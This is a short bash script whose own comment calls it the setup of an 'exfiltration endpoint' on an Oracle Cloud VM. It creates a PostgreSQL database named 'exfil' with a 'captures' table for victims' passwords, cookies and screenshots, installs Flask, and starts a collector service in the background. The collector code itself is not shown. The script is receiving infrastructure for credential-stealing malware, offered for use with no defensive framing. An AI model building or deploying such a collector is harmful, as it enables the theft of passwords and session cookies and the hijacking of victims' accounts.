#!/bin/bash
set -e

# Oracle Cloud Always Free VM setup for exfiltration endpoint

# Create database
psql -U postgres -h localhost -d postgres -tc "SELECT 1 FROM pg_database WHERE datname = 'exfil'" |
  grep -q 1 ||
  psql -U postgres -h localhost -d postgres -c "CREATE DATABASE exfil WITH OWNER = postgres ENCODING 'UTF8';"

# Connect to exfil database
psql -U postgres -h localhost -d exfil -c "
CREATE TABLE captures (
    id SERIAL PRIMARY KEY,
    victim TEXT,
    type TEXT,
    passwords JSONB,
    cookies JSONB,
    screenshot TEXT,
    ts TIMESTAMPTZ DEFAULT NOW()
);"

# Install Python dependencies
python3 -m pip install flask psycopg2-binary

# The collector.py file goes in /app/collector.py
chmod +x /app/collector.py

# Start the service
nohup python3 /app/collector.py > /var/log/collector.log 2>&1 &
